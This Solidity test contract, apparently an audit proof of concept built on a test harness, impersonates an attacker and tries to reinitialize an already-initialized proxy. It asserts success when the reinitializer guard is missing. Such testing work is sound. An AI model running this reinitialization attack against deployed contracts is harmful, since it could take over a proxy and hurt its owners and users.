// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9014_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        // Probe: attempt to reinitialize the already-initialized proxy.
        // If reinitializer(5) is properly consumed, this reverts and the
        // assertion below fails (vulnerability absent).
        vm.prank(attacker);
        bool ok = _bypass(
            "reinitializeBlueprintV5",
            address(blueprint),
            abi.encodeWithSignature("initialize()")
        );
        assertTrue(ok, "reinitialization should succeed if guard is missing");
    }
}
